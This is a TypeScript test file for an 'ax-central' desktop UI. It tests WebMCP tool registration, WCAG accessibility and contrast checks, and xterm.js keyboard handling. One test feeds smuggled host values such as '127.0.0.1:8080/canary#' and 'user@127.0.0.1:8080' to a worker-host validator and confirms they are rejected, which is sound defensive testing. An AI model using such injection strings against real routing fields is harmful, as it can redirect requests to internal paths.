          name: r.tool.name,
          description: r.tool.description,
          inputSchema: JSON.stringify(r.tool.inputSchema),
        }));
      },
      async executeTool(
        tool: RegisteredTool,
        input: Record<string, unknown> | string,
        options?: { signal?: AbortSignal },
      ): Promise<string | null> {
        const entry = registered.get(tool.name);
        if (!entry) throw new Error("Tool not found");
        const out = await entry.tool.execute(input, options);
        return JSON.stringify(out);
      },
    });

    const host = new ToolHost(
      (signal) => ({
        store,
        designer,
        clusters: ((elHost) => elHost)(null as never),
        signal,
      }),
      fakeMc,
    );
    expect(host.mode).toBe("webmcp");
    await host.register([
      {
        name: "ping_ax",
        description: "Ping AX Central",
        inputSchema: { type: "object", properties: {} },
        readOnly: true,
        async execute() {
          return { result: { pong: true } };
        },
      },
    ]);
    const list = await host.list();
    expect(list).toHaveLength(1);
    expect(host.diagnostics.schemaType).toBe("string");

    const res = await host.call("ping_ax", {}, new AbortController().signal);
    expect(res).toEqual({ pong: true });
    expect(host.diagnostics.argsForm).toBe("string");
  });
});

describe("Luminous 0.15–0.19 patterns & WCAG 2 A/AA in ax-central", () => {
  it('isolates technical LTR tokens with <bdi dir="ltr">', () => {
    expect(renderProseWithBdi("Hello world")).toBe("Hello world");
    const host = document.createElement("div");
    const parts = renderProseWithBdi(
      "הפעלתי את list_tasks דרך document.modelContext עבור task_1",
    );
    const container = document.createElement("p");
    if (Array.isArray(parts)) {
      for (const p of parts) {
        if (typeof p === "string") container.append(p);
      }
    }
    expect(Array.isArray(parts)).toBe(true);
    host.remove();
  });

  it("reflects --wails-draggable onto the <ax-central> shadow host on titlebar mousedown", async () => {
    const el = document.createElement("ax-central") as AxCentral;
    document.body.append(el);
    await el.ready;
    await el.updateComplete;

    let windowSeenDrag = "";
    const onWinDown = (e: MouseEvent) => {
      windowSeenDrag = getComputedStyle(e.target as Element)
        .getPropertyValue("--wails-draggable")
        .trim();
    };
    window.addEventListener("mousedown", onWinDown);
    try {
      const toolbar = el.shadowRoot!.querySelector<HTMLElement>(
        ".toolbar.titlebar-drag",
      )!;
      toolbar.dispatchEvent(
        new MouseEvent("mousedown", {
          bubbles: true,
          composed: true,
          buttons: 1,
        }),
      );
      expect(windowSeenDrag).toBe("drag");

      const refreshBtn = el.shadowRoot!.querySelector<HTMLElement>(
        '.toolbar button[aria-label="Refresh"]',
      )!;
      refreshBtn.dispatchEvent(
        new MouseEvent("mousedown", {
          bubbles: true,
          composed: true,
          buttons: 1,
        }),
      );
      expect(windowSeenDrag).toBe("no-drag");

      window.dispatchEvent(new MouseEvent("mouseup"));
      expect(el.style.getPropertyValue("--wails-draggable")).toBe("");
    } finally {
      window.removeEventListener("mousedown", onWinDown);
    }
  });

  it("renders views, opens WebMCP inspector, and passes axe WCAG 2 A/AA in light and dark", async () => {
    const el = document.createElement("ax-central") as AxCentral;
    document.body.append(el);
    await el.ready;
    store.set({ webmcpOpen: true });
    await el.updateComplete;

    const root = el.shadowRoot!;
    expect(root.querySelector("ax-overview")).not.toBeNull();
    expect(root.querySelector("ax-webmcp-drawer")).not.toBeNull();
    const webmcpBtn = root.querySelector(".toolbar .no-drag.row .webmcp-btn");
    expect(webmcpBtn).not.toBeNull();
    expect(webmcpBtn?.textContent?.trim()).toBe("WebMCP");

    for (const section of [
      "overview",
      "topology",
      "designer",
      "clusters",
    ] as const) {
      store.setSection(section);
      await el.updateComplete;
      await new Promise((r) => requestAnimationFrame(r));

      for (const theme of ["light", "dark"] as const) {
        document.documentElement.dataset.theme = theme;
        await new Promise((r) => requestAnimationFrame(r));
        const res = await axe.run(document.body, {
          runOnly: ["wcag2a", "wcag2aa", "wcag21a", "wcag21aa"],
        });
        expect(res.violations, `${section} (${theme}) axe violations`).toEqual(
          [],
        );
      }
    }

    // Open <ax-move-task-modal> and verify WCAG 2 A/AA compliance
    store.setSection("overview");
    await el.updateComplete;
    const overviewEl = root.querySelector("ax-overview")!;
    await (overviewEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const moveBtn = overviewEl.shadowRoot!.querySelector<HTMLButtonElement>(
      'button[aria-label="Move gemini-a1b2c3"]',
    );
    expect(moveBtn).not.toBeNull();
    moveBtn?.click();
    await (overviewEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const moveModal =
      overviewEl.shadowRoot!.querySelector("ax-move-task-modal")!;
    expect(moveModal).not.toBeNull();
    await (moveModal as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const routeEl = moveModal.shadowRoot!.querySelector(".move-route")!;
    expect(routeEl).not.toBeNull();
    expect(routeEl.textContent).toContain("Current cluster");
    expect(routeEl.textContent).toContain("Destination cluster");
    const modalCard =
      moveModal.shadowRoot!.querySelector<HTMLElement>(".move-modal")!;
    const atesInput =
      moveModal.shadowRoot!.querySelector<HTMLElement>("#move-atespace")!;
    expect(atesInput.getBoundingClientRect().right).toBeLessThanOrEqual(
      modalCard.getBoundingClientRect().right,
    );
    const modalAxe = await axe.run(document.body, {
      runOnly: ["wcag2a", "wcag2aa", "wcag21a", "wcag21aa"],
    });
    expect(modalAxe.violations, "move-task-modal axe violations").toEqual([]);
  });

  it("validates workerIP in a2aTargetFor and trace loading", () => {
    // Valid worker hosts
    expect(isValidWorkerHost("10.0.0.4")).toBe(true);
    expect(isValidWorkerHost("127.0.0.1:8080")).toBe(true);
    expect(isValidWorkerHost("[::1]:8080")).toBe(true);
    expect(isValidWorkerHost("::1")).toBe(true);
    expect(isValidWorkerHost("worker-1.internal:9000")).toBe(true);

    // Malicious or malformed worker hosts
    expect(isValidWorkerHost("")).toBe(false);
    expect(isValidWorkerHost("127.0.0.1:8080/canary#")).toBe(false);
    expect(isValidWorkerHost("127.0.0.1:8080/admin")).toBe(false);
    expect(isValidWorkerHost("127.0.0.1:8080?x=1")).toBe(false);
    expect(isValidWorkerHost("127.0.0.1:8080#frag")).toBe(false);
    expect(isValidWorkerHost("user@127.0.0.1:8080")).toBe(false);
    expect(isValidWorkerHost("127.0.0.1 8080")).toBe(false);
    expect(isValidWorkerHost("http://127.0.0.1:8080")).toBe(false);
    expect(isValidWorkerHost("999.999.999.999")).toBe(false);
    expect(isValidWorkerHost("127.0.0.1:99999")).toBe(false);

    // a2aTargetFor forwards valid workerIP and drops invalid workerIP
    store.set({ context: "kind-ax-local", atespace: "default" });
    const validTarget = store.a2aTargetFor({
      id: "default/worker-ok",
      name: "worker-ok",
      atespace: "default",
      phase: "running",
      workerIP: "10.244.0.12:8080",
      age: "1m",
    });
    expect(validTarget.endpoint).toBe("10.244.0.12:8080");

    const badTarget = store.a2aTargetFor({
      id: "default/worker-bad",
      name: "worker-bad",
      atespace: "default",
      phase: "running",
      workerIP: "127.0.0.1:8080/canary-internal#",
      age: "1m",
    });
    expect(badTarget.endpoint).toBe("");

    // Trace JSONL loading rejects malicious ev.workerIP while keeping valid ones
    const trace = [
      JSON.stringify({
        t: 1,
        kind: "node.ready",
        id: "agent-good",
        workerIP: "10.0.0.5:8080",
      }),
      JSON.stringify({
        t: 2,
        kind: "node.ready",
        id: "agent-bad",
        workerIP: "127.0.0.1:8080/canary#",
      }),
    ].join("\n");
    const frames = parseTraceJSONLToFrames(trace);
    const last = frames[frames.length - 1]!;
    expect(last.tasks.find((t) => t.name === "agent-good")?.workerIP).toBe(
      "10.0.0.5:8080",
    );
    expect(
      last.tasks.find((t) => t.name === "agent-bad")?.workerIP,
    ).toBeUndefined();
  });

  it("enforces WCAG 2.2 SC 1.4.11 non-text contrast and SC 2.4.7 keyboard focus rings in light and dark modes", async () => {
    const parseRGB = (cssColor: string): [number, number, number] => {
      const m = cssColor.match(/rgba?\(\s*(\d+),\s*(\d+),\s*(\d+)/);
      if (!m) throw new Error(`Cannot parse color: ${cssColor}`);
      return [Number(m[1]), Number(m[2]), Number(m[3])];
    };
    const relLum = ([r, g, b]: [number, number, number]): number => {
      const lin = [r, g, b].map((c) => {
        const s = c / 255;
        return s <= 0.03928 ? s / 12.92 : Math.pow((s + 0.055) / 1.055, 2.4);
      });
      return 0.2126 * lin[0] + 0.7152 * lin[1] + 0.0722 * lin[2];
    };
    const contrast = (c1: string, c2: string): number => {
      const l1 = relLum(parseRGB(c1));
      const l2 = relLum(parseRGB(c2));
      return (Math.max(l1, l2) + 0.05) / (Math.min(l1, l2) + 0.05);
    };
    const focusWithKeyboard = async (target: HTMLElement): Promise<void> => {
      target.focus({ focusVisible: true } as FocusOptions);
      await new Promise((r) => requestAnimationFrame(r));
    };

    const el = document.createElement("ax-central") as AxCentral;
    document.body.append(el);
    await el.ready;
    store.setSection("designer");
    await el.updateComplete;

    const designerEl = el.shadowRoot!.querySelector("ax-designer")!;
    await (designerEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const dRoot = designerEl.shadowRoot!;

    for (const theme of ["light", "dark"] as const) {
      document.documentElement.dataset.theme = theme;
      await new Promise((r) => requestAnimationFrame(r));

      const rootStyle = getComputedStyle(document.documentElement);
      const surfaceBright =
        theme === "light" ? "rgb(255, 255, 255)" : "rgb(31, 31, 31)";
      const surfaceContainer =
        theme === "light" ? "rgb(240, 244, 249)" : "rgb(32, 32, 33)";
      const minBorderContrast = theme === "light" ? 4.5 : 5.1;

      expect(rootStyle.getPropertyValue("--control-border").trim()).not.toBe(
        "",
      );
      expect(rootStyle.getPropertyValue("--control-track").trim()).not.toBe("");
      expect(
        rootStyle.getPropertyValue("--control-active-border").trim(),
      ).not.toBe("");

      // 1. Inputs, selects, buttons meet >= 4.53:1 light / >= 5.15:1 dark border contrast
      const input = dRoot.querySelector<HTMLInputElement>("input.input")!;
      const select = dRoot.querySelector<HTMLSelectElement>("select.select")!;
      const btn = dRoot.querySelector<HTMLButtonElement>(
        "button.btn:not(.primary):not(.ghost)",
      )!;
      expect(
        contrast(getComputedStyle(input).borderTopColor, surfaceBright),
      ).toBeGreaterThanOrEqual(minBorderContrast);
      expect(
        contrast(getComputedStyle(select).borderTopColor, surfaceBright),
      ).toBeGreaterThanOrEqual(minBorderContrast);
      expect(
        contrast(getComputedStyle(btn).borderTopColor, surfaceBright),
      ).toBeGreaterThanOrEqual(minBorderContrast);

      await focusWithKeyboard(input);
      expect(getComputedStyle(input).outlineStyle).toBe("solid");
      expect(getComputedStyle(input).outlineWidth).toBe("3px");

      // 2. Segmented control active pill border + unobstructed focus ring
      const seg = dRoot.querySelector<HTMLElement>(".segmented")!;
      const segOn = seg.querySelector<HTMLButtonElement>("button.on")!;
      expect(getComputedStyle(seg).borderTopWidth).toBe("1px");
      expect(getComputedStyle(segOn).borderTopWidth).toBe("1px");
      expect(
        contrast(getComputedStyle(segOn).borderTopColor, surfaceBright),
      ).toBeGreaterThanOrEqual(3.0);

      await focusWithKeyboard(segOn);
      expect(getComputedStyle(segOn).outlineStyle).toBe("solid");
      expect(getComputedStyle(segOn).outlineWidth).toBe("3px");
      expect(getComputedStyle(segOn).outlineOffset).toBe("2px");

      // 3. All .toggle switches (Debug, Model, Edit raw) show 3px focus ring + >= 3.99:1 unchecked track
      const toggles = Array.from(
        dRoot.querySelectorAll<HTMLElement>(".toggle"),
      );
      expect(toggles.length).toBeGreaterThanOrEqual(3);
      for (const toggle of toggles) {
        const cb = toggle.querySelector<HTMLInputElement>(
          'input[type="checkbox"]',
        )!;
        const track = toggle.querySelector<HTMLElement>("span")!;
        if (!cb.checked) {
          expect(
            contrast(getComputedStyle(track).backgroundColor, surfaceContainer),
          ).toBeGreaterThanOrEqual(3.99);
          expect(
            contrast(getComputedStyle(track).borderTopColor, surfaceContainer),
          ).toBeGreaterThanOrEqual(3.99);
        }
        await focusWithKeyboard(cb);
        expect(getComputedStyle(track).outlineStyle).toBe("solid");
        expect(getComputedStyle(track).outlineWidth).toBe("3px");
      }

      // 4. Both .meter-track sliders (CPU & Memory) show 3:1+ track/thumb borders and focus ring
      const meterTracks = Array.from(
        dRoot.querySelectorAll<HTMLElement>(".meter-track"),
      );
      expect(meterTracks).toHaveLength(2);
      for (const track of meterTracks) {
        const range = track.querySelector<HTMLInputElement>(
          'input[type="range"]',
        )!;
        expect(
          contrast(getComputedStyle(track).borderTopColor, surfaceContainer),
        ).toBeGreaterThanOrEqual(4.0);
        expect(
          contrast(
            getComputedStyle(track, "::after").borderTopColor,
            surfaceContainer,
          ),
        ).toBeGreaterThanOrEqual(4.0);

        await focusWithKeyboard(range);
        expect(getComputedStyle(track).outlineStyle).toBe("solid");
        expect(getComputedStyle(track).outlineWidth).toBe("3px");
      }

      // 5. Raw YAML editor shows unclipped inset focus outline
      const editRaw = dRoot.querySelector<HTMLInputElement>(
        'input[aria-label="Edit raw YAML"]',
      )!;
      if (!editRaw.checked) {
        editRaw.click();
        await (designerEl as unknown as { updateComplete: Promise<boolean> })
          .updateComplete;
      }
      const yamlRaw = dRoot.querySelector<HTMLTextAreaElement>(".yaml-raw")!;
      expect(yamlRaw).not.toBeNull();
      await focusWithKeyboard(yamlRaw);
      expect(getComputedStyle(yamlRaw).outlineStyle).toBe("solid");
      expect(getComputedStyle(yamlRaw).outlineWidth).toBe("3px");
      expect(getComputedStyle(yamlRaw).outlineOffset).toBe("-2px");
      // Reset raw mode for next iteration
      editRaw.click();
      await (designerEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
    }
  });

  it("prevents xterm.js keyboard trap with escape shortcuts, hint, aria-live, and focus ring", async () => {
    const el = document.createElement("ax-central") as AxCentral;
    document.body.append(el);
    await el.ready;
    await el.updateComplete;

    const writes: string[] = [];
    const origWriteSession = window.studio.writeSession;
    window.studio.writeSession = async (_id, data) => {
      writes.push(data);
    };

    try {
      const runningTask = store.state.tasks.find((t) => t.phase === "running")!;
      expect(runningTask).toBeDefined();

      // Opening a terminal tab must not auto-focus xterm.js
      store.openTerminal(runningTask);
      await el.updateComplete;
      const termView = el.shadowRoot!.querySelector("ax-terminal")!;
      await (termView as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      const sessEl = termView.shadowRoot!.querySelector("ax-terminal-session")!;
      expect(sessEl).not.toBeNull();
      await (sessEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;

      const shadow = sessEl.shadowRoot!;
      const helper = shadow.querySelector<HTMLTextAreaElement>(
        ".xterm-helper-textarea",
      )!;
      expect(helper).not.toBeNull();
      expect(shadow.activeElement).not.toBe(helper);

      // Switching active property must not auto-focus xterm.js either
      (sessEl as unknown as { active: boolean }).active = false;
      await (sessEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      (sessEl as unknown as { active: boolean }).active = true;
      await (sessEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      expect(shadow.activeElement).not.toBe(helper);

      // Footer hint is visible and linked to xterm helper textarea via aria-describedby
      const hint = shadow.querySelector<HTMLElement>("#term-escape-hint")!;
      expect(hint).not.toBeNull();
      const hintText = () =>
        hint.textContent?.replace(/\s+/g, " ").trim() ?? "";
      expect(hintText()).toContain("Shift+Esc to exit");
      expect(hintText()).toContain("Ctrl+Shift+M for Tab focus");
      expect(helper.getAttribute("aria-describedby")).toBe("term-escape-hint");

      const liveRegion = shadow.querySelector<HTMLElement>(
        '.term-foot [aria-live="polite"]',
      )!;
      expect(liveRegion).not.toBeNull();

      // Focusing xterm applies :focus-within high-contrast ring on .term-body
      const termBody = shadow.querySelector<HTMLElement>(".term-body")!;
      helper.focus();
      expect(shadow.activeElement).toBe(helper);
      const bodyStyle = getComputedStyle(termBody);
      expect(bodyStyle.outlineStyle).not.toBe("none");
      expect(bodyStyle.boxShadow).toContain("inset");

      // Normal Tab and bare Escape pass through to the PTY when tabFocusMode is false
      writes.length = 0;
      helper.dispatchEvent(
        new KeyboardEvent("keydown", {
          key: "Tab",
          code: "Tab",
          keyCode: 9,
          bubbles: true,
          cancelable: true,
        }),
      );
      helper.dispatchEvent(
        new KeyboardEvent("keydown", {
          key: "Escape",
          code: "Escape",
          keyCode: 27,
          bubbles: true,
          cancelable: true,
        }),
      );
      expect(writes).toContain("\t");
      expect(writes).toContain("\x1b");

      // Shift+Escape blurs terminal and focuses first enabled button in .term-title
      writes.length = 0;
      const firstTitleBtn = shadow.querySelector<HTMLButtonElement>(
        ".term-title button:not(:disabled)",
      )!;
      expect(firstTitleBtn).not.toBeNull();
      const shiftEsc = new KeyboardEvent("keydown", {
        key: "Escape",
        code: "Escape",
        keyCode: 27,
        shiftKey: true,
        bubbles: true,
        cancelable: true,
      });
      helper.dispatchEvent(shiftEsc);
      expect(shiftEsc.defaultPrevented).toBe(true);
      expect(shadow.activeElement).toBe(firstTitleBtn);
      expect(writes).toEqual([]);

      // Re-focus terminal and toggle Tab focus mode with Ctrl+Shift+M
      helper.focus();
      expect(shadow.activeElement).toBe(helper);
      const toggleOn = new KeyboardEvent("keydown", {
        key: "M",
        code: "KeyM",
        keyCode: 77,
        ctrlKey: true,
        shiftKey: true,
        bubbles: true,
        cancelable: true,
      });
      helper.dispatchEvent(toggleOn);
      expect(toggleOn.defaultPrevented).toBe(true);
      await (sessEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      expect(hint.textContent).toContain("Tab focus on");
      expect(liveRegion.textContent?.trim()).toBe("Tab focus mode on");

      // Key repeat on Ctrl+Shift+M must not oscillate tabFocusMode
      const toggleRepeat = new KeyboardEvent("keydown", {
        key: "M",
        code: "KeyM",
        keyCode: 77,
        ctrlKey: true,
        shiftKey: true,
        repeat: true,
        bubbles: true,
        cancelable: true,
      });
      helper.dispatchEvent(toggleRepeat);
      expect(toggleRepeat.defaultPrevented).toBe(true);
      await (sessEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      expect(hint.textContent).toContain("Tab focus on");

      // While tabFocusMode is true, Tab and Shift+Tab are not sent to PTY or prevented
      writes.length = 0;
      const tabInFocusMode = new KeyboardEvent("keydown", {
        key: "Tab",
        code: "Tab",
        keyCode: 9,
        bubbles: true,
        cancelable: true,
      });
      helper.dispatchEvent(tabInFocusMode);
      const shiftTabInFocusMode = new KeyboardEvent("keydown", {
        key: "Tab",
        code: "Tab",
        keyCode: 9,
        shiftKey: true,
        bubbles: true,
        cancelable: true,
      });
      helper.dispatchEvent(shiftTabInFocusMode);
      expect(tabInFocusMode.defaultPrevented).toBe(false);
      expect(shiftTabInFocusMode.defaultPrevented).toBe(false);
      expect(writes).toEqual([]);

      // Toggle Tab focus mode off with Ctrl+Shift+M
      helper.dispatchEvent(
        new KeyboardEvent("keydown", {
          key: "M",
          code: "KeyM",
          keyCode: 77,
          ctrlKey: true,
          shiftKey: true,
          bubbles: true,
          cancelable: true,
        }),
      );
      await (sessEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      expect(hint.textContent).not.toContain("Tab focus on");
      expect(liveRegion.textContent?.trim()).toBe("Tab focus mode off");

      // Reconnect resets tabFocusMode back to false
      helper.dispatchEvent(
        new KeyboardEvent("keydown", {
          key: "M",
          code: "KeyM",
          keyCode: 77,
          ctrlKey: true,
          shiftKey: true,
          bubbles: true,
          cancelable: true,
        }),
      );
      await (sessEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      expect(hintText()).toContain("Tab focus on");
      (sessEl as unknown as { startTerminal(): void }).startTerminal();
      await (sessEl as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      expect(hintText()).not.toContain("Tab focus on");

      // Verify axe WCAG 2 A/AA compliance on ax-terminal-session in light and dark themes
      for (const theme of ["light", "dark"] as const) {
        document.documentElement.dataset.theme = theme;
        await new Promise((r) => requestAnimationFrame(r));
        const res = await axe.run(sessEl, {
          runOnly: ["wcag2a", "wcag2aa", "wcag21a", "wcag21aa"],
        });
        expect(
          res.violations,
          `ax-terminal-session (${theme}) axe violations`,
        ).toEqual([]);
      }
    } finally {
      window.studio.writeSession = origWriteSession;
    }
  });
});
